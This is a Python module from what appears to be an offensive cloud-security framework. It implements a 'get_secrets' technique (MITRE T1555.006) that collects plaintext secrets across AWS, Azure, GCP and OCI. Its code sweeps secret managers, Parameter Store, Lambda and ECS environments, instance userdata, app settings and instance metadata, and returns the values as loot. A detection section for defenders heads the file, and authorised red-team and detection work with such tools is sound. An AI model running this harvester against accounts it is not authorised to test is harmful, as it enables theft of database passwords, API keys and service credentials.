# ================================================================
# TECHNIQUE: collection/get_secrets
# ----------------------------------------------------------------
# TACTIC:    Collection (TA0009)
# ATT&CK:    T1555.006 — Credentials from Password Stores: Cloud Secrets Management Stores
#            (credential-access id; kept under collection/ with the loot-gathering ops)
#
# PURPOSE:
#   Retrieve secret values from cloud secret management services.
#   These secrets often include database passwords, API keys,
#   service account credentials, and application tokens.
#
# PROVIDERS: aws, azure, gcp, oci
#
# HOW IT WORKS:
#   Aggregates secret VALUES from the dedicated secret-management service
#   AND the secondary places keys hide (the name-only inventory precursor
#   is enum_secrets). All sources are pure reads. `--param sources=` (CSV)
#   restricts the run; default = try every source for the active provider.
#   AWS   — secretsmanager (ListSecrets + GetSecretValue), ssm (Parameter
#           Store GetParametersByPath WithDecryption), lambda-env
#           (function Environment.Variables), ecs (task-def container env),
#           userdata (EC2 DescribeInstanceAttribute userData, b64-decoded),
#           cfn (CloudFormation stack params/outputs, NoEcho skipped).
#   Azure — keyvault (data-plane list/get), appsettings (App Service /
#           Function app application settings + connection strings),
#           automation (Automation account variables — encrypted values
#           are withheld by the API). VM custom-data is write-only via ARM
#           (not returned on GET) so it is not retrievable and is excluded.
#   GCP   — secretmanager (ListSecrets + AccessSecretVersion), gce-metadata
#           (instance + project metadata, incl. startup-script), gcf-env
#           (Cloud Functions gen2 env), run-env (Cloud Run container env).
#   OCI   — vault (Vault secrets across compartments: list_secrets +
#           get_secret_bundle, base64-decoded).
#
# DETECTION (Blue Team):
#   Managed stores: AWS CloudTrail secretsmanager:GetSecretValue; Azure
#   Key Vault data-plane SecretGet (vault AuditEvent); GCP Cloud Audit
#   SecretManagerService.AccessSecretVersion. Secondary AWS sources are
#   read-plane calls that are quieter but still logged: CloudTrail
#   GetParametersByPath (ssm:*WithDecryption=true is a strong signal),
#   GetFunctionConfiguration / ListFunctions, DescribeTaskDefinition,
#   DescribeInstanceAttribute (userData), DescribeStacks. Azure secondary
#   reads: Microsoft.Web/sites/config/list (app settings + connection
#   strings) and Automation variable list — both in the activity log.
#   GCP secondary reads: compute.instances.aggregatedList, cloudfunctions
#   list, run.services.list — Cloud Audit DATA-access logs (often disabled
#   by default, so enable them on sensitive projects). Alert on one
#   principal sweeping many of these in a short window — that fan-out is
#   the tell, more than any single call. OCI: Vault GetSecretBundle +
#   ListSecrets in the Audit service.
#
# SAFE:      Yes
# ================================================================

from __future__ import annotations

import base64
import logging
from typing import Any

from quantum_mechanic.core.context import ExecutionContext
from quantum_mechanic.core.technique import Parameter, technique
from quantum_mechanic.techniques._shared import secret_sources as _sources

logger = logging.getLogger(__name__)

# Secret sources per provider, in run order. "secretsmanager" (AWS) / the
# dedicated managed store is always the first source; the rest are the
# secondary places keys hide (KMS-5). See
# docs/design/2026-11-28-get-secrets-key-derivation.md.
AWS_SOURCES = ["secretsmanager", "ssm", "lambda-env", "ecs", "userdata", "cfn"]
AZURE_SOURCES = ["keyvault", "appsettings", "automation"]
GCP_SOURCES = ["secretmanager", "gce-metadata", "gcf-env", "run-env"]

try:
    from google.cloud import resourcemanager_v3, secretmanager
except ImportError:
    resourcemanager_v3 = None  # type: ignore[assignment]
    secretmanager = None  # type: ignore[assignment]

# ----------------------------------------------------------------
# Loot schema — Declarative table mapping
# ----------------------------------------------------------------
LOOT_ITEMS_KEY = "secrets"
LOOT_SCHEMA = [
    ("vault", "Vault/Manager", "bold cyan"),
    ("name", "Secret Name", "white"),
    ("value", "Value", "yellow"),
    ("content_type", "Content Type", "dim"),
]


@technique(
    technique_id="collection/get_secrets",
    tactic="collection",
    mitre_id="T1555.006",
    providers=["aws", "azure", "gcp", "oci"],
    severity="high",
    safe=True,
    description="Retrieve secrets from cloud secret managers.",
    loot_schema=LOOT_SCHEMA,
    loot_items_key=LOOT_ITEMS_KEY,
    parameters=[
        Parameter(
            "target",
            "A specific vault, manager, or project secret container to search.",
            required=False,
        ),
        Parameter("secret_name", "A specific secret name to retrieve.", required=False),
        Parameter(
            "sources",
            "Comma-separated subset of secret sources to try (default: all for "
            "the active provider). AWS: secretsmanager,ssm,lambda-env,ecs,"
            "userdata,cfn. Azure: keyvault,appsettings,automation. "
            "GCP: secretmanager,gce-metadata,gcf-env,run-env.",
            required=False,
        ),
        Parameter(
            "region",
            "AWS only: restrict the sweep to one region (e.g. us-east-1). "
            "Default is every available region, which is thorough but slow.",
            required=False,
        ),
    ],
)
def execute(ctx: ExecutionContext) -> dict[str, Any]:
    """Retrieve secrets from cloud secret managers."""
    return run_secret_collection(ctx)


def run_secret_collection(ctx: ExecutionContext) -> dict[str, Any]:
    """Dispatch cross-provider secret retrieval to the correct provider branch."""
    if ctx.provider_name == "aws":
        return _aws(ctx)
    if ctx.provider_name == "azure":
        return _azure(ctx)
    if ctx.provider_name == "gcp":
        return _gcp(ctx)
    if ctx.provider_name == "oci":
        return _oci(ctx)

    return {"error": f"Provider {ctx.provider_name} not implemented.", "secrets": []}


def _selected_sources(ctx: ExecutionContext, all_sources: list[str]) -> list[str]:
    """Resolve the `sources` CSV param to an ordered subset (default: all)."""
    raw = ctx.get_param("sources")
    if not raw:
        return list(all_sources)
    requested = {s.strip().lower() for s in str(raw).split(",") if s.strip()}
    return [s for s in all_sources if s in requested]


def _filter_rows(
    rows: list[dict[str, Any]], target: str | None, secret_name: str | None
) -> list[dict[str, Any]]:
    """Apply `target` (source-label substring) / `secret_name` (exact) filters."""
    out = rows
    if target:
        out = [r for r in out if target in str(r.get("vault", ""))]
    if secret_name:
        out = [r for r in out if r.get("name") == secret_name]
    return out


def _aws_secrets_manager(ctx: ExecutionContext) -> list[dict[str, Any]]:
    """Retrieve AWS Secrets Manager payloads (the dedicated managed store)."""
    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    session = ctx.session
    secrets: list[dict[str, Any]] = []

    for region in _sources.aws_regions(session, "secretsmanager", ctx.get_param("region")):
        try:
            client = session.client("secretsmanager", region_name=region)
            next_token = None
            while True:
                kwargs = {"NextToken": next_token} if next_token else {}
                response = client.list_secrets(**kwargs)
                for secret in response.get("SecretList", []):
                    name = secret.get("Name")
                    arn = secret.get("ARN", "")
                    if not name:
                        continue
                    if target and target not in {name, arn}:
                        continue
                    if secret_name_param and secret_name_param not in {name, arn}:
                        continue

                    try:
                        value_resp = client.get_secret_value(SecretId=arn or name)
                        if "SecretString" in value_resp:
                            value = value_resp["SecretString"]
                            content_type = "text/plain"
                        else:
                            value = base64.b64encode(value_resp.get("SecretBinary", b"")).decode(
                                "ascii"
                            )
                            content_type = "binary/base64"
                    except Exception as e:
                        ctx.warn(f"Failed to access secret {name} in region {region}: {e}")
                        value = "[ACCESS DENIED]"
                        content_type = "Unknown"

                    secrets.append(
                        {
                            "vault": f"secretsmanager:{region}",
                            "name": name,
                            "value": value,
                            "content_type": content_type,
                        }
                    )

                next_token = response.get("NextToken")
                if not next_token:
                    break
        except Exception as e:
            ctx.warn(f"Failed to list Secrets Manager secrets in region {region}: {e}")

    return secrets


# Secondary AWS sources (the managed store is handled separately above).
_AWS_EXTRA_COLLECTORS = {
    "ssm": _sources.aws_ssm_parameters,
    "lambda-env": _sources.aws_lambda_env,
    "ecs": _sources.aws_ecs_task_secrets,
    "userdata": _sources.aws_ec2_userdata,
    "cfn": _sources.aws_cloudformation,
}


def _aws(ctx: ExecutionContext) -> dict[str, Any]:
    """Aggregate AWS secrets: the managed store plus the secondary places keys hide."""
    selected = _selected_sources(ctx, AWS_SOURCES)
    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    secrets: list[dict[str, Any]] = []

    if "secretsmanager" in selected:
        secrets.extend(_aws_secrets_manager(ctx))

    extra: list[dict[str, Any]] = []
    for src in selected:
        collector = _AWS_EXTRA_COLLECTORS.get(src)
        if collector is not None:
            extra.extend(collector(ctx))
    secrets.extend(_filter_rows(extra, target, secret_name_param))

    return {
        "provider": "aws",
        "secrets": secrets,
        "count": len(secrets),
        "sources": selected,
    }


def _azure_keyvault(ctx: ExecutionContext) -> list[dict[str, Any]]:
    """Retrieve Azure Key Vault secrets (the dedicated managed store)."""
    try:
        from azure.core.exceptions import ClientAuthenticationError, ResourceNotFoundError
        from azure.keyvault.secrets import SecretClient
        from azure.mgmt.keyvault import KeyVaultManagementClient
        from azure.mgmt.subscription import SubscriptionClient
    except ImportError:
        ctx.warn("azure-mgmt-keyvault or azure-keyvault-secrets not installed.")
        return []

    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    cred = ctx.session
    secrets = []

    vault_uris = []
    try:
        if target:
            if target.startswith("https://") and ".vault.azure.net" in target:
                vault_uris.append((target.split("//")[1].split(".")[0], target))
            else:
                sub_client = SubscriptionClient(cred)
                for sub in sub_client.subscriptions.list():
                    try:
                        kv_client = KeyVaultManagementClient(cred, sub.subscription_id)
                        for vault in kv_client.vaults.list():
                            if vault.name != target:
                                continue

                            full_vault = vault
                            if not getattr(vault, "properties", None) or not getattr(
                                vault.properties, "vault_uri", None
                            ):
                                try:
                                    rg = vault.id.split("/")[4]
                                    full_vault = kv_client.vaults.get(rg, vault.name)
                                except Exception as e:
                                    logger.debug(
                                        "Failed to get properties for vault %s: %s",
                                        vault.name,
                                        e,
                                    )

                            vault_uris.append((full_vault.name, full_vault.properties.vault_uri))
                            break
                    except Exception as e:
                        logger.debug("Failed listing vaults: %s", e)
                        continue
        else:
            sub_client = SubscriptionClient(cred)
            for sub in sub_client.subscriptions.list():
                try:
                    kv_client = KeyVaultManagementClient(cred, sub.subscription_id)
                    for vault in kv_client.vaults.list():
                        full_vault = vault
                        if not getattr(vault, "properties", None) or not getattr(
                            vault.properties, "vault_uri", None
                        ):
                            try:
                                rg = vault.id.split("/")[4]
                                full_vault = kv_client.vaults.get(rg, vault.name)
                            except Exception as e:
                                logger.debug(
                                    "Failed to get properties for vault %s: %s",
                                    vault.name,
                                    e,
                                )

                        vault_uris.append((full_vault.name, full_vault.properties.vault_uri))
                except Exception as e:
                    ctx.warn(f"Failed to list vaults in sub {sub.subscription_id}: {e}")
    except Exception as e:
        ctx.warn(f"Key Vault discovery failed: {e}")
        return secrets

    for vault_name, vault_uri in vault_uris:
        ctx.info(f"Azure: Accessing vault {vault_name} ({vault_uri})...")
        try:
            client = SecretClient(vault_url=vault_uri, credential=cred)

            if secret_name_param:
                try:
                    secret = client.get_secret(secret_name_param)
                    secrets.append(
                        {
                            "vault": f"keyvault:{vault_name}",
                            "name": secret.name,
                            "value": secret.value,
                            "content_type": secret.properties.content_type or "Unknown",
                        }
                    )
                except ResourceNotFoundError:
                    ctx.warn(f"Secret {secret_name_param} not found in vault {vault_name}.")
                except ClientAuthenticationError:
                    ctx.warn(f"Access denied to secret {secret_name_param} in vault {vault_name}.")
            else:
                try:
                    for secret_prop in client.list_properties_of_secrets():
                        try:
                            secret = client.get_secret(secret_prop.name)
                            secrets.append(
                                {
                                    "vault": f"keyvault:{vault_name}",
                                    "name": secret.name,
                                    "value": secret.value,
                                    "content_type": secret.properties.content_type or "Unknown",
                                }
                            )
                        except ClientAuthenticationError:
                            secrets.append(
                                {
                                    "vault": f"keyvault:{vault_name}",
                                    "name": secret_prop.name,
                                    "value": "[ACCESS DENIED]",
                                    "content_type": secret_prop.content_type or "Unknown",
                                }
                            )
                except ClientAuthenticationError:
                    ctx.warn(f"Access denied listing secrets in vault {vault_name}.")

        except Exception as e:
            logger.debug("Failed to connect to vault %s: %s", vault_name, e)

    return secrets


# Secondary Azure sources (Key Vault is handled separately above).
_AZURE_EXTRA_COLLECTORS = {
    "appsettings": _sources.azure_app_settings,
    "automation": _sources.azure_automation_variables,
}


def _azure(ctx: ExecutionContext) -> dict[str, Any]:
    """Aggregate Azure secrets: Key Vault plus app settings and Automation vars."""
    selected = _selected_sources(ctx, AZURE_SOURCES)
    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    secrets: list[dict[str, Any]] = []

    if "keyvault" in selected:
        secrets.extend(_azure_keyvault(ctx))

    extra: list[dict[str, Any]] = []
    for src in selected:
        collector = _AZURE_EXTRA_COLLECTORS.get(src)
        if collector is not None:
            extra.extend(collector(ctx))
    secrets.extend(_filter_rows(extra, target, secret_name_param))

    return {
        "provider": "azure",
        "secrets": secrets,
        "count": len(secrets),
        "sources": selected,
    }


def _gcp_projects(ctx: ExecutionContext) -> list[str]:
    """Discover accessible GCP project ids (Resource Manager), whoami fallback.

    Kept here (not in secret_sources) so it uses this module's resourcemanager_v3
    import, which the GCP unit tests patch. The result is passed to every GCP
    source so discovery runs once.
    """
    projects: list[str] = []
    if resourcemanager_v3 is not None:
        try:
            project_client = resourcemanager_v3.ProjectsClient(credentials=ctx.session)
            for project in project_client.search_projects():
                if getattr(project, "project_id", None):
                    projects.append(project.project_id)
        except Exception as e:
            ctx.warn(f"Could not list projects via Resource Manager: {e}")

    whoami_res = ctx.whoami()
    account_id = getattr(whoami_res, "account_id", None)
    if not projects and account_id and account_id != "unknown":
        projects.append(account_id)
    return sorted(set(projects))


def _gcp_secret_manager(ctx: ExecutionContext, projects: list[str]) -> list[dict[str, Any]]:
    """Retrieve GCP Secret Manager payloads (the dedicated managed store)."""
    if secretmanager is None:
        ctx.warn("google-cloud-secret-manager not installed; skipping Secret Manager")
        return []

    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    secrets: list[dict[str, Any]] = []
    client = secretmanager.SecretManagerServiceClient(credentials=ctx.session)

    for project_id in projects:
        try:
            for secret in client.list_secrets(request={"parent": f"projects/{project_id}"}):
                secret_name = secret.name.split("/")[-1]
                if target and secret_name != target:
                    continue
                if secret_name_param and secret_name != secret_name_param:
                    continue

                version_name = f"{secret.name}/versions/latest"
                try:
                    version = client.access_secret_version(request={"name": version_name})
                    payload = version.payload.data.decode("utf-8", errors="replace")
                    content_type = getattr(secret, "annotations", {}) or {}
                    inferred_type = content_type.get("content_type", "Unknown")
                except Exception as e:
                    ctx.warn(f"Failed to access secret {secret_name} in project {project_id}: {e}")
                    payload = "[ACCESS DENIED]"
                    inferred_type = "Unknown"

                secrets.append(
                    {
                        "vault": f"secretmanager:{project_id}",
                        "name": secret_name,
                        "value": payload,
                        "content_type": inferred_type,
                    }
                )
        except Exception as e:
            ctx.warn(f"Failed to list Secret Manager secrets in project {project_id}: {e}")

    return secrets


# Secondary GCP sources (Secret Manager is handled separately above). Each takes
# (ctx, projects) because get_secrets owns project discovery.
_GCP_EXTRA_COLLECTORS = {
    "gce-metadata": _sources.gcp_instance_metadata,
    "gcf-env": _sources.gcp_functions_env,
    "run-env": _sources.gcp_run_env,
}


def _gcp(ctx: ExecutionContext) -> dict[str, Any]:
    """Aggregate GCP secrets: Secret Manager plus GCE metadata, Functions, Run env."""
    selected = _selected_sources(ctx, GCP_SOURCES)
    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    projects = _gcp_projects(ctx)
    secrets: list[dict[str, Any]] = []

    if "secretmanager" in selected:
        secrets.extend(_gcp_secret_manager(ctx, projects))

    extra: list[dict[str, Any]] = []
    for src in selected:
        collector = _GCP_EXTRA_COLLECTORS.get(src)
        if collector is not None:
            extra.extend(collector(ctx, projects))
    secrets.extend(_filter_rows(extra, target, secret_name_param))

    return {
        "provider": "gcp",
        "secrets": secrets,
        "count": len(secrets),
        "sources": selected,
    }


def _oci(ctx: ExecutionContext) -> dict[str, Any]:
    """Retrieve OCI Vault secret contents across compartments.

    ctx.session is a dict with 'config' and optionally 'signer' keys, matching the
    OCI provider's authenticate() return value (same contract as enum_compute).
    """
    try:
        import oci
    except ImportError:
        return {
            "provider": "oci",
            "secrets": [],
            "count": 0,
            "sources": ["vault"],
            "note": "oci not installed.",
        }

    target = ctx.get_param("target")
    secret_name_param = ctx.get_param("secret_name")
    secrets: list[dict[str, Any]] = []

    try:
        config = ctx.session["config"]
        signer = ctx.session.get("signer")
        client_kwargs = {"config": {}, "signer": signer} if signer else {"config": config}
        identity = oci.identity.IdentityClient(**client_kwargs)
        vaults = oci.vault.VaultsClient(**client_kwargs)
        secrets_client = oci.secrets.SecretsClient(**client_kwargs)

        tenancy_id = config.get("tenancy")
        compartment_ids = [tenancy_id] if tenancy_id else []
        try:
            compartment_ids += [
                c.id
                for c in identity.list_compartments(
                    tenancy_id, compartment_id_in_subtree=True
                ).data
            ]
        except Exception as e:
            ctx.warn(f"OCI list_compartments failed: {e}")

        for cid in compartment_ids:
            try:
                summaries = vaults.list_secrets(compartment_id=cid).data
            except Exception as e:
                ctx.warn(f"OCI list_secrets in compartment {cid} failed: {e}")
                continue
            for summary in summaries:
                if getattr(summary, "lifecycle_state", None) in (
                    "DELETED",
                    "DELETING",
                    "PENDING_DELETION",
                ):
                    continue
                sname = summary.secret_name
                if secret_name_param and sname != secret_name_param:
                    continue
                if target and target not in (sname, cid):
                    continue
                try:
                    bundle = secrets_client.get_secret_bundle(secret_id=summary.id).data
                    raw = getattr(bundle.secret_bundle_content, "content", None)
                    value = (
                        base64.b64decode(raw).decode("utf-8", errors="replace") if raw else ""
                    )
                except Exception as e:
                    ctx.warn(f"OCI get_secret_bundle for {sname} failed: {e}")
                    value = "[ACCESS DENIED]"
                secrets.append(
                    {
                        "vault": f"oci-vault:{cid}",
                        "name": sname,
                        "value": value,
                        "content_type": "oci-vault-secret",
                    }
                )
    except Exception as e:
        ctx.warn(f"OCI Vault retrieval failed: {e}")

    return {
        "provider": "oci",
        "secrets": secrets,
        "count": len(secrets),
        "sources": ["vault"],
    }
